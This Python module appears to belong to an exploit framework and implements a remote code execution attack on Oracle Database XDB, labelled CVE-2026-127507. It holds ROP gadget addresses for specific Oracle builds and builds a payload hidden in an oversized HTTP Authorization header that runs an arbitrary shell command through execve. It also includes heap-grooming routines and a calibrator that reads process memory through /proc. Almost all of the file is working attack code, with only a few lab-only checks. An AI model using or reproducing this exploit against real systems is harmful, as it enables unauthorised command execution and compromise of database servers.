#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Oracle24Shell XDB ROP primitives (CVE-2026-127507)."""
from __future__ import annotations
import os, secrets, struct, time
from typing import Any, Dict, Optional
from lib.protocols.oracle.xdb_binary import OracleXdbBinary, load_oracle_xdb_profile
from lib.protocols.oracle.xdb_tns import OracleXdbConnection, OracleXdbTns, fingerprint_na_version

def p64(value):
    return struct.pack("<Q", value)

# Layout constants (request/blob), shared by the exploit family:
PATH_OFF = 0x00               # PATH=... envp string
SH_OFF = 0x60                 # "/bin/sh"
ARG_C_OFF = 0x68              # "-c"
CMD_OFF = 0x70                # user command
ARGV_OFF = 0x240              # argv pointer array
ENVP_OFF = 0x280              # envp pointer array

FILLER_START = 54             # request offset of malicious credential filler
B0_START = 8182               # request offset of the 2nd TNS DATA payload
BUILTIN_PROFILES = {
    "23.26.3.0.0": {
        "version": "23.26.3.0.0",
        "arch": "x86_64-linux",
        "gadgets": {
            "pop_rdi": 0x0127DFE2,
            "pop_rsi": 0x0114387E,
            "pop_rdx": 0x010012B2,
            "pop_rcx": 0x01281B07,
            "pop_rax": 0x011EB374,
            "mov_ptr_rdi_rcx": 0x08D5FBAB,
            "syscall": 0x01005137,
            "pivot": 0x17B6C138,
            "stack_skip": 0x0734C92A,
        },
        "bss": 0x204AE780,
        "cred_len": 0x33EC,
        "syscall_nr": 59,
    },
    # Oracle Net reports 19.0.0.0.0 for the tested 19.3 RU. This profile's
    # allocator phase is lab-calibrated and therefore requires --19c-pid.
    "19.0.0.0.0": {
        "version": "19.3.0.0.0",
        "arch": "x86_64-linux",
        "strategy": "oracle19c-local",
        "gadgets": {
            "pop_rdi": 0x00490112,
            "pop_rsi": 0x0046F265,
            "pop_rdx": 0x0046136E,
            "pop_rcx": 0x00465EBA,
            "pop_rax": 0x0045C870,
            "mov_ptr_rdi_rcx": 0x06A3037B,
            "syscall": 0x0048B141,
            "pivot": 0x0FBE088C,
            "stack_skip": 0x0533D16A,
        },
        "bss": 0x172F6500,
        "cred_len": 0x3958,
        "setup_cred_len": 0x3548,
        "header_value_len": 1168,
        "phase_probe_e": 2080,
        "phase_advance": 11,
        "phase_advance_e": [
            -14368, -343315296, -6112, -14368, -343298384, -8184,
            -6112, -343306840, -6112, -14368, -343306840,
        ],
        "scan_lo": 0x0EB000000,
        "scan_hi": 0x136000000,
        "syscall_nr": 59,
    },
}

def profile_header_block(profile):
    value_len = int(profile.get("header_value_len", 0))
    if value_len < 0:
        raise ValueError("header_value_len must not be negative")
    if not value_len:
        return b""
    return b"X-H000: " + b"P" * value_len + b"\r\n"


def build_rop_payload(command, profile, marker=b""):
    if not isinstance(command, (bytes, bytearray)):
        command = command.encode()
    if b"\r" in command or b"\n" in command:
        raise ValueError("command must not contain CR/LF bytes")
    if len(command) + 1 > ARGV_OFF - CMD_OFF:
        raise ValueError("command too long")

    g = profile["gadgets"]
    cmd_bss = profile["bss"]
    syscall_nr = profile.get("syscall_nr", 59)
    headers = profile_header_block(profile)
    cred_len = profile["cred_len"]
    filler_len = cred_len - 2
    filler_start = FILLER_START + len(headers)
    prefix_len = B0_START - filler_start
    blob_len = filler_len - prefix_len
    if prefix_len < 0 or blob_len < 0x90:
        raise ValueError("profile request geometry does not fit the second TNS packet")
    blob = bytearray(blob_len)

    def put64(off, value):
        blob[off:off + 8] = p64(value)

    # b0[0] is popped by PIVOT's ret; skip over the mandatory [b0+0x50] slot.
    put64(0x00, g["stack_skip"])
    put64(0x50, g["pivot"])
    put64(0x88, 0)

    chain = bytearray()

    def emit(*values):
        for value in values:
            chain.extend(p64(value) if isinstance(value, int) else value)

    def emit_write(addr, data):
        data = data + b"\x00" * ((8 - len(data) % 8) % 8)
        for i in range(0, len(data), 8):
            emit(g["pop_rdi"], addr + i, g["pop_rcx"], data[i:i + 8],
                 g["mov_ptr_rdi_rcx"])

    path_env = b"PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin\x00"
    assert len(path_env) <= SH_OFF

    emit_write(cmd_bss + PATH_OFF, path_env)
    emit_write(cmd_bss + SH_OFF, b"/bin/sh\x00")
    emit_write(cmd_bss + ARG_C_OFF, b"-c\x00")
    emit_write(cmd_bss + CMD_OFF, command + b"\x00")
    emit_write(
        cmd_bss + ARGV_OFF,
        b"".join(p64(x) for x in (
            cmd_bss + SH_OFF, cmd_bss + ARG_C_OFF, cmd_bss + CMD_OFF, 0,
        )),
    )
    emit_write(cmd_bss + ENVP_OFF, p64(cmd_bss + PATH_OFF) + p64(0))

    # execve("/bin/sh", ["/bin/sh", "-c", command, NULL], ["PATH=...", NULL])
    emit(g["pop_rdi"], cmd_bss + SH_OFF,
         g["pop_rsi"], cmd_bss + ARGV_OFF,
         g["pop_rdx"], cmd_bss + ENVP_OFF,
         g["pop_rax"], syscall_nr,
         g["syscall"])

    if 0x90 + len(chain) > len(blob):
        raise ValueError("payload too large")
    blob[0x90:0x90 + len(chain)] = chain

    if not isinstance(marker, (bytes, bytearray)):
        marker = marker.encode()
    if b"\r" in marker or b"\n" in marker or len(marker) > prefix_len:
        raise ValueError("invalid payload marker")
    if prefix_len + len(blob) != filler_len:
        raise AssertionError("payload sizing mismatch")
    filler = bytes(marker) + b"A" * (prefix_len - len(marker)) + bytes(blob)
    if b"\r" in filler or b"\n" in filler:
        raise AssertionError("payload contains CR/LF")

    req = (
        b"GET / HTTP/1.1\r\n"
        b"Host: 127.0.0.1\r\n" + headers +
        b"Authorization: aws \":" + filler + b"\r\n\r\n"
    )
    if len(req) != cred_len + 56 + len(headers):
        raise AssertionError("unexpected request length %d" % len(req))
    if req.find(bytes(blob)) != B0_START:
        raise AssertionError("ROP blob is not at the second TNS DATA payload")
    return req


def build_normal_request(ch, profile, cred_len=None, tag=b"A"):
    cred_len = cred_len or profile["cred_len"]
    headers = profile_header_block(profile)
    cred = b'"' + tag + b'":' + ch * (cred_len - 3 - len(tag))
    if len(cred) != cred_len:
        raise AssertionError("credential sizing mismatch")
    req = (
        b"GET / HTTP/1.1\r\n"
        b"Host: 127.0.0.1\r\n" + headers +
        b"Authorization: aws " + cred + b"\r\n\r\n"
    )
    if len(req) != cred_len + 56 + len(headers):
        raise AssertionError("unexpected request length %d" % len(req))
    return req


# ---------------------------------------------------------------------------
# Oracle 19c local alignment calibrator
# ---------------------------------------------------------------------------
class LocalOracleMemory:
    """Read the lab dispatcher SGA to correlate live request slots."""

    def __init__(self, pid, profile):
        self.fd = os.open("/proc/%d/mem" % pid, os.O_RDONLY)
        self.lo = int(profile.get("scan_lo", 0x0EB000000))
        self.hi = int(profile.get("scan_hi", 0x136000000))
        self.requests = self._scan_requests()

    def close(self):
        os.close(self.fd)

    def read(self, address, size):
        if address < 0x1000 or address >= (1 << 47):
            return b""
        try:
            return os.pread(self.fd, size, address)
        except (OSError, OverflowError):
            return b""

    def u64(self, address):
        data = self.read(address, 8)
        return struct.unpack("<Q", data)[0] if len(data) == 8 else 0

    def _scan_requests(self):
        out = []
        address = self.lo
        chunk_size = 8 * 1024 * 1024
        while address < self.hi:
            size = min(chunk_size, self.hi - address)
            data = self.read(address, size)
            cursor = data.find(b"qmh_reqheap")
            while cursor >= 0:
                out.append(address + cursor - 0x17C)
                cursor = data.find(b"qmh_reqheap", cursor + 1)
            address += size
        return sorted(set(out))

    def find_user(self, tag):
        for attempt in range(2):
            matches = []
            for req in self.requests:
                user = self.u64(req + 0x68)
                if user and self.read(user, len(tag) + 1).startswith(tag):
                    d0 = self.u64(req + 0xD0)
                    conn = d0 - 0x70 if d0 else 0
                    matches.append({
                        "req": req,
                        "user": user,
                        "E": user + 0xFFFF - (req + 0xD8),
                        "conn": conn,
                        "conn_low": conn & 0xFF,
                    })
            if len(matches) == 1:
                return matches[0]
            if len(matches) > 1:
                return None
            self.requests = self._scan_requests()
        return None


def send_one_request(host, port, service, request, delay):
    conn = OracleXdbConnection(host, port, service)
    try:
        conn.send_app(request)
        time.sleep(delay)
        try:
            conn.read_tns_packet()
        except Exception:
            pass
    finally:
        conn.close()


def churn_19c_connections(host, port, service, count=16):
    conns = []
    for _ in range(count):
        try:
            conns.append(OracleXdbConnection(host, port, service))
        except Exception:
            pass
    request = (
        b"GET / HTTP/1.1\r\nHost: x\r\n"
        b"Authorization: aws \"C\":x\r\n\r\n"
    )
    for conn in conns:
        try:
            conn.send_app(request)
        except Exception:
            pass
    time.sleep(0.4)
    for conn in conns:
        conn.close()


def exploit_19c_local(host, port, service, command, profile, pid,
                      connections, delay, verbose=True):
    """Run the measured 19.3 phase calibrator on an authorised local lab.

    This mode intentionally requires same-host /proc readback. It fails closed
    if the measured E phase or conn-low condition is absent; the constants are
    not claimed to be a restart-independent remote grooming schedule.
    """
    if host not in ("127.0.0.1", "localhost", "::1"):
        if verbose:
            print("[!] --19c-pid requires a loopback target on the same host")
        return 2

    memory = LocalOracleMemory(pid, profile)
    setup_len = int(profile["setup_cred_len"])
    phase_e = int(profile["phase_probe_e"])
    phase_advance = int(profile["phase_advance"])
    phase_advance_e = [int(value) for value in profile.get("phase_advance_e", [])]
    if len(phase_advance_e) != phase_advance:
        if verbose:
            print("[!] 19c profile has no complete phase transcript")
        memory.close()
        return 2
    limit = max(int(connections), 96)
    run_nonce = secrets.token_hex(4).encode()
    sequence = 0
    try:
        while sequence < limit:
            sequence += 1
            tag = b"L" + run_nonce + ("%04d" % sequence).encode()
            request = build_normal_request(
                b"B", profile, cred_len=setup_len, tag=tag)
            send_one_request(host, port, service, request, delay)
            state = memory.find_user(tag)
            if state is None:
                continue
            if verbose:
                print("[*] 19c probe %d: req=%#x E=%d connlow=%#x" % (
                    sequence, state["req"], state["E"], state["conn_low"]))
            if state["conn_low"] != 0x68:
                churn_19c_connections(host, port, service)
                continue
            if state["E"] != phase_e:
                continue

            if verbose:
                print("[*] 19c phase found; advancing %d requests" % phase_advance)
            for advance_index in range(phase_advance):
                sequence += 1;
                tag = b"L" + run_nonce + ("%04d" % sequence).encode()
                request = build_normal_request(
                    b"B", profile, cred_len=setup_len, tag=tag)
                send_one_request(host, port, service, request, delay)
                advanced = memory.find_user(tag)
                expected_e = phase_advance_e[advance_index]
                if (advanced is None or advanced["conn_low"] != 0x68 or
                        advanced["E"] != expected_e):
                    if verbose:
                        print("[!] 19c phase lost during setup step %d" % (
                            advance_index + 1))
                    return 2

            payload_marker = b"P" + run_nonce
            send_one_request(
                host, port, service,
                build_rop_payload(command, profile, marker=payload_marker),
                max(delay, 0.05),
            )
            payload_state = memory.find_user(b":" + payload_marker)
            if (payload_state is None or payload_state["conn_low"] != 0x68 or
                    payload_state["E"] != 0):
                if verbose:
                    print("[!] 19c payload alignment was not verified; refusing success")
                return 2
            if verbose:
                print("[*] 19c payload alignment verified (E=0, connlow=0x68)")
            return 0

        if verbose:
            print("[!] measured 19c allocator phase was not reached")
        return 2
    finally:
        memory.close()


# ---------------------------------------------------------------------------
# Exploit
# ---------------------------------------------------------------------------
def exploit_once(host, port, service, command, connections, delay, verbose=True,
                 profile=None):
    conns = []
    for i in range(connections):
        try:
            conns.append(OracleXdbConnection(host, port, service))
        except Exception as exc:
            if verbose:
                print("[!] connect %d failed: %s" % (i, exc))
            break

    if not conns:
        if verbose:
            print("[!] no connections established")
        return 2

    version = fingerprint_na_version(conns[0].na_resp)
    if profile is None:
        profile = BUILTIN_PROFILES.get(version)
        if profile is None:
            if verbose:
                print("[!] unsupported build fingerprint: %s" % version)
                print("    derive a profile from the target's oracle binary: "
                      "poc.py --derive <binary> --out profile.json")
                print("    then pass it with --profile profile.json")
            for c in conns:
                c.close()
            return 2
        if verbose:
            print("[*] fingerprint %s -> builtin profile" % version)
    elif verbose:
        print("[*] fingerprint %s -> profile %s" % (version, profile.get("version", "custom")))

    if version and version.startswith("19.") and profile.get("strategy") != "oracle19c-local":
        if verbose:
            print("[!] Oracle 19c profiles require the measured local strategy")
        for c in conns:
            c.close()
        return 2

    if profile.get("patched"):
        if verbose:
            print("[!] derived profile says this build carries the bounds-check fix; aborting")
        for c in conns:
            c.close()
        return 1

    if profile.get("strategy") == "oracle19c-local":
        if verbose:
            print("[!] Oracle 19c requires the measured local mode (--19c-pid)")
        for c in conns:
            c.close()
        return 2

    try:
        req_setup_1 = build_normal_request(b"B", profile)
        req_setup_2 = build_normal_request(b"C", profile)
        req_malicious = build_rop_payload(command, profile)
    except Exception as exc:
        if verbose:
            print("[!] payload construction failed: %s" % exc)
        for c in conns:
            c.close()
        return 2

    if verbose:
        print("[*] prepared %d connections, triggering sequentially" % len(conns))

    malicious_sent = 0
    for i, conn in enumerate(conns):
        try:
            conn.send_app(req_setup_1)
            time.sleep(delay)
            conn.send_app(req_setup_2)
            time.sleep(delay)
            conn.send_app(req_malicious)
            malicious_sent += 1
            time.sleep(max(delay, 0.5))
        except Exception as exc:
            if verbose:
                print("[!] connection %d died during trigger: %s" % (i, exc))
        if verbose and (i + 1) % 10 == 0:
            print("[*] attempted %d/%d connections" % (i + 1, len(conns)))

    for conn in conns:
        conn.close()
    return 0 if malicious_sent else 2


class Oracle24shell(OracleXdbTns, OracleXdbBinary):
    """Mixin: Oracle24Shell RCE chain (CVE-2026-127507)."""

    def oracle24shell_builtin_profiles(self):
        return BUILTIN_PROFILES

    def oracle24shell_load_profile(self, spec: str):
        return load_oracle_xdb_profile(spec, builtins=BUILTIN_PROFILES)

    def oracle24shell_probe(self, host=None, port=None, service=None, log=None) -> int:
        return self.oracle_xdb_probe_auth(host=host, port=port, service=service, log=log)

    def oracle24shell_run(
        self,
        command,
        connections,
        delay,
        profile=None,
        oracle19c_pid=None,
        host=None,
        port=None,
        service=None,
        verbose=True,
    ) -> int:
        host = host or getattr(self, "target", None)
        port = int(port if port is not None else getattr(self, "port", 1521))
        service = self.oracle_xdb_service(service)
        if oracle19c_pid is not None:
            prof = profile or dict(BUILTIN_PROFILES["19.0.0.0.0"])
            return exploit_19c_local(
                host,
                port,
                service,
                command,
                prof,
                oracle19c_pid,
                connections,
                delay,
                verbose=verbose,
            )
        return exploit_once(
            host,
            port,
            service,
            command,
            connections,
            delay,
            verbose=verbose,
            profile=profile,
        )
